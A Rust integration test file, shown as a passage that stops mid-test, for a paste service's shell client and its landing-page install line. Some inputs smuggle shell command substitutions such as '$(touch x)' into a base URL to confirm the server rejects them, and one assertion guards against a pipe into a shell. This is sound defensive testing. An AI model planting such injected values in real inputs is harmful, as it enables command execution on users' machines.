//! The command line client, `client/scrip`, run with `sh` against a test
//! server on 127.0.0.1, with HOME and XDG_STATE_HOME in a temporary folder.
//! A test that runs the script skips itself, with a line on stderr, when `sh`
//! or `curl` is not on the PATH, and a test of encrypted pastes also when
//! `age` or `age-keygen` is not. A test of ssh keys needs `ssh-keygen`, one
//! that types a passphrase needs `script` of util-linux for a terminal, and
//! one that runs without a terminal needs `setsid` of util-linux. One that is
//! there and fails fails the test.
#![cfg(unix)]

mod support;

use std::ffi::OsString;
use std::fs::Permissions;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Output, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use support::{far, get, request, serve, TestServer};

const SCRIPT: &str = include_str!("../client/scrip");
const SCRIPT_PATH: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/client/scrip");
const TOKEN: &str = "0123456789abcdef0123456789abcdef";
const ARMOUR: &[u8] = b"-----BEGIN AGE ENCRYPTED FILE-----\n";

/// Every program the script runs, builtins of most shells included.
const TOOLS: [&str; 18] = [
    "curl",
    "sed",
    "cat",
    "head",
    "tr",
    "date",
    "mkdir",
    "chmod",
    "mv",
    "rm",
    "rmdir",
    "sleep",
    "printf",
    "grep",
    "kill",
    "uname",
    "age",
    "age-keygen",
];

/// A paste that age 1.4.0 made with a post-quantum key, and that key, for
/// the one case the tests cannot make at run time: a paste of a new age
/// read with an old one. The key protects nothing else.
const PQ_KEY: &str =
    "AGE-SECRET-KEY-PQ-12E3XMZYS40YXWDKPH9NF8XJH6R0M3Q30M9Z0DX8CHQ5TKSNYUUXSNHF88R";
const PQ_PLAIN: &[u8] = b"made by age 1.4.0 with a post-quantum key\n";
const PQ_ARMOUR: &str = "\
-----BEGIN AGE ENCRYPTED FILE-----
YWdlLWVuY3J5cHRpb24ub3JnL3YxCi0+IG1sa2VtNzY4eDI1NTE5IE94dnVPemVh
SjhndzJIbmgrNVdvckdJM1BMUWduWUEzWktsUEg2V1lUWENXQzZDNlhRRDNhYmR1
RkZ0OUtMVVp5RFJBdzh4QkhPVGU4ZWYrUS9HTDM5aEVNV2tnWVhkVC9iWmJaUHZo
NUJ1WmRWbkxra2oyL24zZGtCdGxYTkQxd0YvdXNXVXpKNFUxaysvMHVmVllHOWRq
ZTRxM0VHK2VjMCtwdUZSZFMrVXJuTzlmN3paeHpUQktLb2Q3ZWxJT0FldTdKbTRq
Z1JKOC90R0VYZjdtbytaWEV5QUFRWjNWN1NOYTNiNDFpYU5mTDRZVmtMUkJuOGRa
N0dXYnFwamE3RU1rNk1CVHc4ZlpUeHhNb3UyNDYySW5kRUJLNm9WcEpmaHFJZTZ3
QnNqZiswejBqOW0vNFFVbG5OTWVmV3IzM1o5NFJxV0p2cEJBY3hleWVTa3kycWli
NGd5bGVuNk1kK0JvM3NLYnpHaHRraHVLNWpNQWZTcm1KZmtNaVpqN0xRc0N0Ylpw
Z09JS3ROMlB6WUU4YklRK0lZcGVYSTg2bVM3aSswVTlqVk1CNkJtWklMS3V3U1dK
UzVWdE5ZbWlOM1IyT1I4bzhYc3dMNkJrOG9EU20yRzQxNEYwOFgyVWlhVnJnNEJR
a0NOcDRWVitMZENrSFBmOTdYVFNwdlFuWTZqcXVwZ3VoL1k5Q1FTRnEvZUEwbm1Q
b1BkTGpBR3FlLzNZQnFQYmtxVHMwU0dhSGNsNGpDNklnd1lDNm11M1lRQi80eEdh
RDRTSUZ5VzFSTXA2anFKdHYvWVlmSW1jdlYwOW5nQjl0ZzZjUHVOWHpMRDBFTDJ3
UHYxTHNYU0pJQnEvUEhodWZLeC90a0xRZVd4R2hEb3VKSW1hMlcwdURGSEk2azFJ
aGtEZkRaSTd1dmRjWHJSSlgxTG5SMmhYVTVLampxY2UxSzQ1QW04a0lxSGFqalJn
ZVFLZmsza04rS1NTQXpFUXdZQjE5QU0wdE1hRUsxdFFKSjBnOHlTZ2dmdkdROE92
RmhDaGV3TG11UFpsUjlxQVYyVGkzSDc3NTcxM1Q0MHhqQ0EzLzRSTVdvekh0QzI2
NEVNbXRibjl3am1kQlN4WVQvbEd3Y09LZC9Rd0pZY0hxbGViOFBMSjh0WGdoaHg4
bktiVVF0ZlFWdEJWSlpnTWNZajF3c2grNUNRWE9rWm10RUhXL20rT0FoaWdzUElX
NDVCemgzRFdUazNMc2ltOVNsQUlNQnUxSkJjY0RkSzNpRXJSQlBEcVpVT2Z6UVZY
a1hscFFKcDNZaDFYKzU5VDhhVjAyTXh0K05JbXc2R2Vibm9PMzNaUTlsV2E2eElN
ZFBiZ3hnM3VSZldQNHNiUjdaaUNNSVJHbmdhTkgzZncydWxabExnajRSaVV0K2J2
TUU5UUl1emxwTWxQaXBDUXpKcHp3TXFhV3RTaUJ2MitsUlpjaGVNYjU1YkRrbmgr
cjgxVUJHN3lrVDh0dS9oZjNkQTRFRDNOQkZiVGU3RlplWFhOa1B3d2dwVHpZWlMw
VjdzWkVxSnRuVXRHY3hveElFQ21WTG9LYXNkWUpwV09uSHIzSWNMcE9lVWxIYlIv
dWR0Q0prbHd5cjhLc0FtVDNQeEFZQlljSUcrcVltMzNBSDZyUGVwODhWNEJ6NUlF
N21HN3RFRkdtSkt3MU5WUm9NQ0FTdzdYbTVXT3BYL1RORHREYjRpbmxUa2p0dXoz
clNlek43NTFXSWV2UnJ0MkJQS1ErbXlhaTd5b2dKMHZRaVFsSUNjRnhCVUV5QlJi
bk1pVE9hS1FBMEpBL1RqcUExZEtEK1NndFRCbnRRYUdkTi9VT3RtQTJ2VjhmZm1C
YWo0WkxSTUZLWXlTdEpQNTZMVFhrL09IQ0x2KzJzbmIxSW8vaFNpK0pjZGdQRk4z
QXYvNkNmU0FURnZudmdVSy84ckRUUWZXVm5QNk5ia3dMVndXZDBMWHpoM2lmUQo0
OHNVVDNaVy8xY2JrcWVGUFEvVncxYzhpK1FRSTczTlFNRStuTkF4Y0w4Ci0tLSBv
NFF2eEt0QmVRbzF6Vzh1RzVEOVVFL2ZKKys0NGYyL0RhMzFmb0pBNitFCiujJ0NH
PqyVr/3hKQlpXpFkbcbenzRweWlIOpw7od8AbSp3TPn1G26EtH7iDply4+N+P3Ec
TRuo3lLDIbOUjJfPJ9v2f28RkWci
-----END AGE ENCRYPTED FILE-----
";

/// The start of the second line of the armour of a passphrase paste: the
/// base64 of "age-encryption.org/v1", a line break and "-> scrypt".
const SCRYPT: &str = "YWdlLWVuY3J5cHRpb24ub3JnL3YxCi0+IHNjcnlwdC";

/// The armour of a passphrase paste as far as the script reads it, the start
/// of its second line. The rest of the header is made up, and no age would
/// decrypt it.
const PASSPHRASE_HEADER: &str = "\
-----BEGIN AGE ENCRYPTED FILE-----
YWdlLWVuY3J5cHRpb24ub3JnL3YxCi0+IHNjcnlwdCBjMk55YVhBZ2RHVnpkQ0J6
WVd4MElRIDE4CkFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
QUFBQUEKLS0tIEFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB
QUFBQUEK
-----END AGE ENCRYPTED FILE-----
";

/// Why the script cannot run here, if it cannot. Only a program that is not
/// there counts: a curl that is there but broken fails the tests.
fn missing_tool() -> Option<String> {
    missing(&[("sh", &["-c", "exit 0"]), ("curl", &["--version"])])
}

/// The same for a test of encrypted pastes, which needs age too.
fn missing_age() -> Option<String> {
    missing_tool().or_else(|| missing(&[("age", &["--version"]), ("age-keygen", &["--version"])]))
}

fn missing(probes: &[(&str, &[&str])]) -> Option<String> {
    for &(tool, args) in probes {
        let started = Command::new(tool)
            .args(args)
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
        match started {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                return Some(format!("no {tool} on the PATH"));
            }
            Err(e) => panic!("{tool} is on the PATH but does not start: {e}"),
            Ok(_) => {}
        }
    }
    None
}

/// True when `test` cannot run here. The reason goes to stderr past the
/// harness's capture, so that it shows in the log of a passing run too.
fn skip(test: &str) -> bool {
    skip_for(test, missing_tool())
}

/// The same for a test of encrypted pastes.
fn skip_age(test: &str) -> bool {
    skip_for(test, missing_age())
}

fn skip_for(test: &str, why: Option<String>) -> bool {
    let Some(why) = why else {
        return false;
    };
    let _ = writeln!(std::io::stderr(), "skipping {test}: {why}");
    true
}

/// Why a test of ssh keys cannot run here, if it cannot.
fn missing_ssh_keygen() -> Option<String> {
    missing_age().or_else(|| missing(&[("ssh-keygen", &["-?"])]))
}

/// Why a test that types a passphrase on a terminal cannot run here, if it
/// cannot. The `script` of the BSDs and of busybox takes other options.
fn missing_script() -> Option<String> {
    missing_age().or_else(|| util_linux("script"))
}

/// Why a test that runs the script without a terminal cannot run here, if
/// it cannot. The `setsid` of busybox has no -w.
fn missing_setsid() -> Option<String> {
    missing_age().or_else(|| util_linux("setsid"))
}

fn util_linux(tool: &str) -> Option<String> {
    let started = Command::new(tool)
        .arg("--version")
        .stdin(Stdio::null())
        .output();
    match started {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            Some(format!("no {tool} on the PATH"))
        }
        Err(e) => panic!("{tool} is on the PATH but does not start: {e}"),
        Ok(o) if text(&o.stdout).contains("util-linux") => None,
        Ok(_) => Some(format!(
            "the {tool} on the PATH is not the one of util-linux"
        )),
    }
}

/// A test server that takes as many pastes a minute as a test sends.
async fn server() -> TestServer {
    serve(|c| {
        c.rate_per_minute = 6000.0;
        c.rate_burst = 1000.0;
    })
    .await
}

/// One user of the client, with a home of their own in a temporary folder
/// and SCRIP_URL pointing at a server on 127.0.0.1.
struct User {
    dir: tempfile::TempDir,
    url: Option<String>,
    /// XDG_STATE_HOME, or None to leave it unset.
    state_home: Option<PathBuf>,
    path: OsString,
}

impl User {
    fn new(port: u16) -> User {
        let dir = tempfile::tempdir().unwrap();
        for sub in ["home", "work"] {
            std::fs::create_dir(dir.path().join(sub)).unwrap();
        }
        let state_home = Some(dir.path().join("state"));
        User {
            dir,
            url: Some(format!("http://127.0.0.1:{port}")),
            state_home,
            path: std::env::var_os("PATH").unwrap_or_default(),
        }
    }

    fn home(&self) -> PathBuf {
        self.dir.path().join("home")
    }

    /// The folder the script runs in.
    fn work(&self) -> PathBuf {
        self.dir.path().join("work")
    }

    /// Where the script keeps the tokens. A relative XDG_STATE_HOME does not
    /// count, as the XDG spec says.
    fn folder(&self) -> PathBuf {
        match &self.state_home {
            Some(p) if p.is_absolute() => p.join("scrip"),
            _ => self.home().join(".local/state/scrip"),
        }
    }

    fn tokens(&self) -> PathBuf {
        self.folder().join("tokens")
    }

    /// A file in the work folder with these bytes, as an argument.
    fn file(&self, name: &str, bytes: &[u8]) -> String {
        let p = self.work().join(name);
        std::fs::write(&p, bytes).unwrap();
        p.to_str().unwrap().to_string()
    }

    /// Writes the token file the way earlier runs would have, and returns
    /// its bytes.
    fn seed(&self, text: &str) -> Vec<u8> {
        std::fs::create_dir_all(self.folder()).unwrap();
        std::fs::set_permissions(self.folder(), Permissions::from_mode(0o700)).unwrap();
        std::fs::write(self.tokens(), text).unwrap();
        std::fs::set_permissions(self.tokens(), Permissions::from_mode(0o600)).unwrap();
        text.as_bytes().to_vec()
    }

    /// A PATH with sh and the programs of TOOLS, less the ones in
    /// `left_out`. Each program is a shim that runs it from the PATH of the
    /// tests, where a program can be a wrapper that looks for the real one.
    fn path_without(&self, left_out: &[&str]) -> OsString {
        let bin = self.dir.path().join(format!("bin-{}", left_out.join("-")));
        std::fs::create_dir(&bin).unwrap();
        let path = std::env::var_os("PATH").unwrap_or_default();
        std::os::unix::fs::symlink(which("sh", &path).unwrap(), bin.join("sh")).unwrap();
        for tool in TOOLS {
            if left_out.contains(&tool) || which(tool, &path).is_none() {
                continue;
            }
            let shim = bin.join(tool);
            let path = path.to_str().unwrap();
            std::fs::write(
                &shim,
                format!("#!/bin/sh\nPATH='{path}'\nexec {tool} \"$@\"\n"),
            )
            .unwrap();
            std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
        }
        bin.into_os_string()
    }

    /// `script` with sh, in a clean environment.
    fn command(&self, script: &Path, args: &[&str]) -> Command {
        self.shell_command("sh", script, args)
    }

    /// `script` with another shell, in a clean environment.
    fn shell_command(&self, shell: &str, script: &Path, args: &[&str]) -> Command {
        let mut cmd = Command::new(shell);
        cmd.arg(script).args(args);
        self.setup(&mut cmd);
        cmd
    }

    /// Gives `cmd` the clean environment, folder and pipes of a run.
    fn setup(&self, cmd: &mut Command) {
        cmd.env_clear()
            .env("PATH", &self.path)
            .env("HOME", self.home())
            .current_dir(self.work())
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        if let Some(state_home) = &self.state_home {
            cmd.env("XDG_STATE_HOME", state_home);
        }
        if let Some(url) = &self.url {
            cmd.env("SCRIP_URL", url);
        }
    }

    /// Puts a shim first on the PATH for every program of TOOLS, which logs
    /// its command line to the file it returns: what `ps` would show.
    fn log_command_lines(&mut self) -> PathBuf {
        let log = self.dir.path().join("argv.log");
        let shims = self.dir.path().join("argv-shims");
        std::fs::create_dir(&shims).unwrap();
        for tool in TOOLS {
            let Some(real) = which(tool, &self.path) else {
                continue;
            };
            let shim = shims.join(tool);
            std::fs::write(
                &shim,
                format!(
                    "#!/bin/sh\nprintf '%s\\n' \"{tool} $*\" >>'{}'\nexec '{}' \"$@\"\n",
                    log.display(),
                    real.display()
                ),
            )
            .unwrap();
            std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
        }
        let mut path = OsString::from(&shims);
        path.push(":");
        path.push(&self.path);
        self.path = path;
        log
    }

    /// Starts `script` with sh, in a clean environment, with `input` on its
    /// standard input.
    fn spawn(&self, script: &Path, args: &[&str], input: &[u8]) -> Child {
        let mut child = self.command(script, args).spawn().unwrap();
        // The script may exit without reading its input.
        let _ = child.stdin.take().unwrap().write_all(input);
        child
    }

    fn run_script(&self, script: &Path, args: &[&str], input: &[u8]) -> Output {
        finish(self.spawn(script, args, input))
    }

    fn run(&self, args: &[&str], input: &[u8]) -> Output {
        self.run_script(Path::new(SCRIPT_PATH), args, input)
    }
}

/// Waits for a run of the script and collects its output, less the stdout
/// that the test took. A run that takes more than a minute is killed, so
/// that a hang fails the test and not the whole CI job.
fn finish(mut child: Child) -> Output {
    let drain = |mut pipe: Box<dyn Read + Send>| {
        std::thread::spawn(move || {
            let mut v = Vec::new();
            let _ = pipe.read_to_end(&mut v);
            v
        })
    };
    let stdout = child.stdout.take().map(|p| drain(Box::new(p)));
    let stderr = drain(Box::new(child.stderr.take().unwrap()));
    let deadline = Instant::now() + Duration::from_secs(60);
    let status = loop {
        if let Some(status) = child.try_wait().unwrap() {
            break status;
        }
        if Instant::now() > deadline {
            let _ = child.kill();
            panic!("the script ran for more than a minute");
        }
        std::thread::sleep(Duration::from_millis(10));
    };
    Output {
        status,
        stdout: stdout.map(|t| t.join().unwrap()).unwrap_or_default(),
        stderr: stderr.join().unwrap(),
    }
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

/// The link a paste printed, which has to be all it printed.
fn printed_url(o: &Output) -> String {
    assert!(
        o.status.success(),
        "{:?}, stderr {:?}",
        o.status,
        text(&o.stderr)
    );
    assert!(o.stderr.is_empty(), "stderr {:?}", text(&o.stderr));
    let out = text(&o.stdout);
    let url = out
        .strip_suffix('\n')
        .unwrap_or_else(|| panic!("no newline after the link: {out:?}"));
    assert!(!url.contains('\n'), "more than the link: {out:?}");
    assert!(url.starts_with("https://t.local/"), "{url:?}");
    url.to_string()
}

fn slug_of(url: &str) -> String {
    url.rsplit('/').next().unwrap().to_string()
}

fn raw(port: u16, slug: &str) -> (u16, Vec<u8>) {
    let (st, _, body) = get(port, &format!("/raw/{slug}"));
    (st, body)
}

/// The line `-e` printed, split at `#` into the link and the key. It has to
/// be all the run printed, on either stream.
fn printed_link(o: &Output) -> (String, String) {
    let line = printed_url(o);
    let (url, key) = line
        .split_once('#')
        .unwrap_or_else(|| panic!("no key in {line:?}"));
    assert!(is_key(key), "{line:?}");
    (url.to_string(), key.to_string())
}

/// Whether `key` has the shape of a secret key of age-keygen, classic or
/// post-quantum.
fn is_key(key: &str) -> bool {
    key.strip_prefix("AGE-SECRET-KEY-1")
        .or_else(|| key.strip_prefix("AGE-SECRET-KEY-PQ-1"))
        .is_some_and(|d| {
            d.len() == 58
                && d.bytes()
                    .all(|b| b.is_ascii_digit() || b.is_ascii_uppercase())
        })
}

/// A link the test server printed, with the server's real address.
fn local(url: &str, port: u16) -> String {
    let path = url
        .strip_prefix("https://t.local")
        .unwrap_or_else(|| panic!("{url:?}"));
    format!("http://127.0.0.1:{port}{path}")
}

fn holds(hay: &[u8], needle: &[u8]) -> bool {
    hay.windows(needle.len()).any(|w| w == needle)
}

/// The one line on stderr of a run that failed with exit code 1 and printed
/// nothing on stdout.
fn one_error(o: &Output) -> String {
    assert_eq!(o.status.code(), Some(1), "stderr {:?}", text(&o.stderr));
    assert!(o.stdout.is_empty(), "stdout {:?}", text(&o.stdout));
    let err = text(&o.stderr);
    let line = err.strip_suffix('\n').unwrap_or_else(|| panic!("{err:?}"));
    assert!(
        line.starts_with("scrip: ") && !line.contains('\n'),
        "{err:?}"
    );
    line.to_string()
}

/// A new secret key from age-keygen.
fn new_key() -> String {
    let o = Command::new("age-keygen")
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(o.status.success(), "{o:?}");
    let key = text(&o.stdout).lines().last().unwrap().to_string();
    assert!(is_key(&key), "{key:?}");
    key
}

/// What `age -d` makes of `armour`, with `key` on its standard input.
fn age_decrypt(armour: &[u8], key: &str) -> Output {
    let file = tempfile::NamedTempFile::new().unwrap();
    std::fs::write(file.path(), armour).unwrap();
    let mut child = Command::new("age")
        .args(["-d", "-i", "-"])
        .arg(file.path())
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    stdin.write_all(format!("{key}\n").as_bytes()).unwrap();
    drop(stdin);
    child.wait_with_output().unwrap()
}

/// The first line of `age --version`.
fn age_version() -> String {
    let o = Command::new("age").arg("--version").output().unwrap();
    text(&o.stdout).lines().next().unwrap_or("").to_string()
}

/// The token file as (slug, token, expiry) lines.
fn lines(user: &User) -> Vec<(String, String, i64)> {
    let file = std::fs::read_to_string(user.tokens()).unwrap();
    assert!(file.is_empty() || file.ends_with('\n'), "{file:?}");
    file.lines()
        .map(|l| {
            let f: Vec<&str> = l.split(' ').collect();
            assert_eq!(f.len(), 3, "not slug, token and expiry: {l:?}");
            (f[0].to_string(), f[1].to_string(), f[2].parse().unwrap())
        })
        .collect()
}

fn slugs(user: &User) -> Vec<String> {
    lines(user).into_iter().map(|l| l.0).collect()
}

fn mode(p: &Path) -> u32 {
    std::fs::metadata(p).unwrap().permissions().mode() & 0o777
}

/// The names in a folder, sorted.
fn entries(dir: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

/// This machine's name as the script puts it in the name of a run's folder.
fn host() -> String {
    let o = Command::new("uname").arg("-n").output().unwrap();
    let name = text(&o.stdout).trim_end_matches('\n').to_string();
    let fits = |b: u8| b.is_ascii_alphanumeric() || b"._-".contains(&b);
    if !name.is_empty() && name.len() <= 64 && name.bytes().all(fits) {
        name
    } else {
        "unknown".to_string()
    }
}

/// The folder of the `-e` or `get` run with process ID `pid`.
fn run_folder(user: &User, pid: u32) -> PathBuf {
    user.folder().join(format!("run.{}.{pid}", host()))
}

fn now() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64
}

fn which(tool: &str, path: &OsString) -> Option<PathBuf> {
    std::env::split_paths(path)
        .map(|dir| dir.join(tool))
        .find(|p| {
            std::fs::metadata(p).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
        })
}

/// The shells the tests can run the script with: sh, and oksh and mksh when
/// they are on the PATH.
fn shells() -> Vec<&'static str> {
    let path = std::env::var_os("PATH").unwrap_or_default();
    ["sh", "oksh", "mksh"]
        .into_iter()
        .filter(|shell| which(shell, &path).is_some())
        .collect()
}

/// A server on 127.0.0.1 that gives every request the same answer, for
/// replies a real scrip never sends, and keeps the requests. Dropping it
/// stops it.
struct FakeServer {
    port: u16,
    requests: Arc<Mutex<Vec<Vec<u8>>>>,
    stop: Arc<AtomicBool>,
    thread: Option<std::thread::JoinHandle<()>>,
}

impl FakeServer {
    fn new(status: u16, body: Vec<u8>) -> FakeServer {
        FakeServer::with_headers(status, "Content-Type: application/json\r\n", body)
    }

    /// `headers` holds whole header lines, each ending in CRLF.
    fn with_headers(status: u16, headers: &str, body: Vec<u8>) -> FakeServer {
        let mut reply = format!(
            "HTTP/1.1 {status} Fake\r\n{headers}Content-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        )
        .into_bytes();
        reply.extend_from_slice(&body);
        FakeServer::verbatim(reply)
    }

    /// Answers with `reply` as it is, status line and headers included.
    fn verbatim(reply: Vec<u8>) -> FakeServer {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let thread = std::thread::spawn({
            let (requests, stop) = (requests.clone(), stop.clone());
            move || {
                for conn in listener.incoming() {
                    if stop.load(Ordering::SeqCst) {
                        break;
                    }
                    if let Ok(mut conn) = conn {
                        answer(&mut conn, &reply, &requests);
                    }
                }
            }
        });
        FakeServer {
            port,
            requests,
            stop,
            thread: Some(thread),
        }
    }

    fn url(&self) -> String {
        format!("http://127.0.0.1:{}", self.port)
    }

    /// The requests that arrived in full, as they were sent.
    fn requests(&self) -> Vec<Vec<u8>> {
        self.requests.lock().unwrap().clone()
    }

    fn hits(&self) -> usize {
        self.requests.lock().unwrap().len()
    }
}

impl Drop for FakeServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        // Wakes the accept, which then sees the flag.
        let _ = TcpStream::connect(("127.0.0.1", self.port));
        if let Some(t) = self.thread.take() {
            let _ = t.join();
        }
    }
}

/// Reads a whole request, keeps it, then answers it. The request is kept
/// first, so it is in place before the client can see the answer.
fn answer(conn: &mut TcpStream, reply: &[u8], requests: &Mutex<Vec<Vec<u8>>>) {
    let _ = conn.set_read_timeout(Some(Duration::from_secs(10)));
    let mut req = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut want = None;
    loop {
        if want.is_none() {
            if let Some(end) = req.windows(4).position(|w| w == b"\r\n\r\n") {
                let head = String::from_utf8_lossy(&req[..end]).to_ascii_lowercase();
                let len = head
                    .lines()
                    .find_map(|l| l.strip_prefix("content-length:"))
                    .and_then(|v| v.trim().parse::<usize>().ok())
                    .unwrap_or(0);
                want = Some(end + 4 + len);
            }
        }
        if want.is_some_and(|w| req.len() >= w) {
            break;
        }
        match conn.read(&mut chunk) {
            Ok(n) if n > 0 => req.extend_from_slice(&chunk[..n]),
            _ => return,
        }
    }
    requests.lock().unwrap().push(req);
    let _ = conn.write_all(reply);
}

/// A reply in the shape of the JSON reply to a paste, with these values.
fn reply(v: &[String; 4]) -> Vec<u8> {
    format!(
        "{{\"url\":\"{}\",\"raw_url\":\"{}\",\"delete_token\":\"{}\",\"expires_at\":{}}}\n",
        v[0], v[1], v[2], v[3]
    )
    .into_bytes()
}

#[tokio::test(flavor = "multi_thread")]
async fn the_server_serves_the_client_with_its_base_url_as_default() {
    for base in [
        "https://t.local",
        "http://paste.example.com:8080/p/a_b~c.d-e",
        // Only the built-in base_url itself goes without.
        "http://localhost:8081",
    ] {
        let sv = serve(|c| c.base_url = base.into()).await;
        let (st, h, body) = get(sv.port, "/assets/scrip");
        assert_eq!(st, 200, "{base}");
        assert_eq!(h["content-type"], "text/plain; charset=utf-8");
        assert_eq!(h["x-content-type-options"], "nosniff");
        let expected = SCRIPT.replacen(
            "\ndefault_url=''\n",
            &format!("\ndefault_url='{base}'\n"),
            1,
        );
        assert_ne!(expected, SCRIPT, "the script has lost its default_url line");
        assert_eq!(text(&body), expected, "{base}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn the_default_stays_empty_for_a_base_url_off_the_pattern_or_built_in() {
    // An instance left at the built-in base_url. On a user's machine, that
    // address names the user's own machine.
    let built_in = scrip::config::Config::default().base_url;
    for base in [
        "https://t.local/it's",
        "https://t.local/$(touch x)",
        "https://t.local/`touch x`",
        "https://t.local/a b",
        "https://t.local/a\nb",
        "http://[::1]:8080",
        "https://t.local:8080x",
        built_in.as_str(),
    ] {
        let sv = serve(|c| c.base_url = base.into()).await;
        let (st, _, body) = get(sv.port, "/assets/scrip");
        assert_eq!(st, 200, "{base:?}");
        assert_eq!(text(&body), SCRIPT, "{base:?}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_banned_client_does_not_get_the_client() {
    let sv = serve(|_| {}).await;
    sv.ctx
        .bans
        .replace(vec![("203.0.113.0/24".parse().unwrap(), None)]);
    let (st, _, body) = request(
        sv.port,
        "GET /assets/scrip HTTP/1.0\r\nHost: t.local\r\nX-Forwarded-For: 203.0.113.9\r\n\r\n",
        b"",
    );
    assert_eq!(st, 403);
    assert!(!text(&body).contains("default_url"), "{body:?}");
    let (st, _, _) = get(sv.port, "/assets/scrip");
    assert_eq!(st, 200, "an unbanned client still gets it");
}

#[tokio::test(flavor = "multi_thread")]
async fn the_landing_page_shows_the_install_line() {
    let page = |port: u16| {
        let (st, _, body) = get(port, "/");
        assert_eq!(st, 200);
        text(&body)
    };
    let install = |base: &str| {
        format!("curl -fsS --create-dirs -o ~/.local/bin/scrip {base}/assets/scrip &amp;&amp; chmod +x ~/.local/bin/scrip")
    };
    let shown = |base: &str| {
        format!("<span class=\"k\">curl</span> -fsS --create-dirs -o ~/.local/bin/scrip <span class=\"s\">{base}/assets/scrip</span> &amp;&amp; <span class=\"k\">chmod</span> +x ~/.local/bin/scrip</pre>")
    };
    let plain = "<p class=\"note\">Over plain HTTP, anyone on the way can change the script, so read it before you run it.</p>";
    let usage = "<code>scrip rm &lt;link&gt;</code> deletes the paste.</p>";
    let hides = "<p class=\"note\">A shell function named <code>scrip</code>, like the one above, hides the client.</p>";

    for (base, over_http) in [
        ("https://t.local", false),
        ("https://paste.example.com:8443/p/a_b~c.d-e", false),
        ("http://paste.example.com:8080", true),
    ] {
        let sv = serve(|c| c.base_url = base.into()).await;
        let page = page(sv.port);
        assert!(
            page.contains(&format!("data-cmd=\"{}\"", install(base))),
            "{base}: {page}"
        );
        assert!(page.contains(&shown(base)), "{base}: {page}");
        assert!(page.contains("data-copy=\"x5\""), "{base}: {page}");
        assert_eq!(page.contains(plain), over_http, "{base}: {page}");
        assert!(page.contains(usage), "{base}: {page}");
        assert!(page.contains(hides), "{base}: {page}");
        assert!(!page.contains("<!--"), "{base}: a marker is left: {page}");
        assert!(!page.contains("| sh"), "a pipe into a shell: {page}");
    }

    // A base_url that could end a shell word reaches no install line. The
    // lines about the client go with it, and the rest of the page stays.
    for base in [
        "https://t.local/it's",
        "https://t.local/$(touch x)",
        "http://t.local/a b",
        "http://[::1]:8080",
    ] {
        let sv = serve(|c| c.base_url = base.into()).await;
        let page = page(sv.port);
        for gone in [
            "assets/scrip",
            "x5",
            "scrip client",
            "scrip rm",
            plain,
            hides,
            "<!--",
        ] {
            assert!(!page.contains(gone), "{base:?}: {gone:?} in {page}");
        }
        assert!(
            page.contains("Without it, scrip answers after 5 s of silence.</p>\n    </section>"),
            "{base:?}: {page}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn pastes_a_file_and_standard_input() {
    if skip("pastes_a_file_and_standard_input") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let bytes = b"fn main() {}\n\x00\xff and no newline at the end";
    let file = user.file("main.rs", bytes);

    let from_file = printed_url(&user.run(&[&file], b""));
    let from_stdin = printed_url(&user.run(&[], bytes));
    assert_ne!(from_file, from_stdin);
    for url in [&from_file, &from_stdin] {
        assert_eq!(raw(sv.port, &slug_of(url)), (200, bytes.to_vec()), "{url}");
    }

    assert_eq!(mode(&user.folder()), 0o700);
    assert_eq!(mode(&user.tokens()), 0o600);
    assert_eq!(slugs(&user), [slug_of(&from_file), slug_of(&from_stdin)]);
    for (slug, token, expires) in lines(&user) {
        assert_eq!(token.len(), 32);
        let stored = sv.ctx.store.get_stored(&slug).unwrap().unwrap();
        assert_eq!(expires, stored.expires_at);
    }
    assert_eq!(
        entries(&user.folder()),
        ["tokens"],
        "a temporary file or the lock is left"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn ttl_and_burn_reach_the_server() {
    if skip("ttl_and_burn_reach_the_server") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let file = user.file("f", b"hello\n");
    let near = |expires: i64, secs: i64| (now() + secs - 10..=now() + secs + 10).contains(&expires);

    let slug = slug_of(&printed_url(&user.run(&["-t", "10m", &file], b"")));
    let stored = sv.ctx.store.get_stored(&slug).unwrap().unwrap();
    assert!(near(stored.expires_at, 600), "{}", stored.expires_at);
    assert_eq!(sv.ctx.store.burn_status(&slug).unwrap(), Some(false));

    let slug = slug_of(&printed_url(&user.run(&["-b", &file], b"")));
    assert_eq!(sv.ctx.store.burn_status(&slug).unwrap(), Some(true));

